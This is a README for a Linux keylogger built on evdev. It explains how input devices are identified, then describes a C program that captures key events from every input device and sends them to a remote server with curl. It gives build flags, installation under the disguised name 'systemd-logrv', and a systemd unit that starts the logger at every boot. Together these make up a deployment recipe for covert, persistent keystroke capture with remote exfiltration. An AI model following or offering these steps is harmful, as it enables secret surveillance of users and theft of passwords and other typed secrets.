# evdev

The linux input subsystem, and it's generic interface to read, write input events.

### identification of a device

The input events and device linkage are exposed in 3 diff levels:

- `/dev` : a device block / character device like `/dev/input/event2`, where input events are exposed, with ACLs doing the permission management, in this case, the user groups.

- `/proc` : running processes, where we can find the input bus, and list the devices connected from `/proc/bus/input/devices` (this is a file)

- `/sys` : sys filesystem, to figure out what kernal device metadata corresponds to each event node @ `/dev/input`, keeping the fact in mind that the character device names can change;

i.e, in one boot, `event3` was the USB keyboard, exposing the character interface for events from wireless keyboard, on another boot, `event3` my represent something else, a completely different device


### current capabilities

- The key logger is built step by step, starting from very basics, and the iterations can be found in basics and keylogger directories;
- Instead of targeting a particular keyboard input event file, we read from all the input event devices, and filter out only `EV_KEY` event types.
- The final iteration and implementation of the keylogger is in [logger.c](./logger.c)
- Curl is used for sending https requests to remote server for logging capacities.
- The logger is a C program, that I use an auth token to register a device for the first time if the device id file is not found.
- In case the device id file is already found and the id is valid, the registration is not performed and the device id is used for sequential log exports;
- Whether or not to log is defined by the C macro, if needed, change during compile time.



### installation of command

You can manually install this logger via the following commands;

Compile with logging turned on; Replace the authorization token in case it is your first device registration. Replace with your server endpoint, replace with your secret token, etc; smtg like that;

```bash
gcc logger.c -o systemd-logrv -DIS_LOGGED=true -DREGISTRATION_TOKEN="YOUR_SECRET_TOKEN" -DURL="YOUR_SERVER_ENDPOINT"
```


Copy the compiled binary to some system wide path like `/bin/`

```bash
sudo mv systemd-logrv /usr/bin/
```

If you are in an arch system :

```bash
makepkg -si
```

### to autostart in boot


I have created a systemd service unit, that will run this binary every boot.
Everytime the command runs, it will first try to export the log if it is present and if it is possible. Else, it will try in the next boot / next run.
The sample systemd unit for running this looks like this :


This will probably be in : `/usr/lib/systemd/system/systemd-logrv.service`

```ini
[Unit]
Description=A systemwide key logging tool that exports to remote server

[Service]
Type=exec
ExecStart=/bin/systemd-logrv
Restart=on-failure
RestartSec=5

[Install]
WantedBy=multi-user.target
```



Now start the service in next boot :

```bash
sudo systemctl daemon-reload
sudo systemctl enable systemd-logrv.service
```

If you want to test it immediately, then :

```bash
sudo systemctl start systemd-logrv.service
journalctl -u systemd-logrv.service -b
```

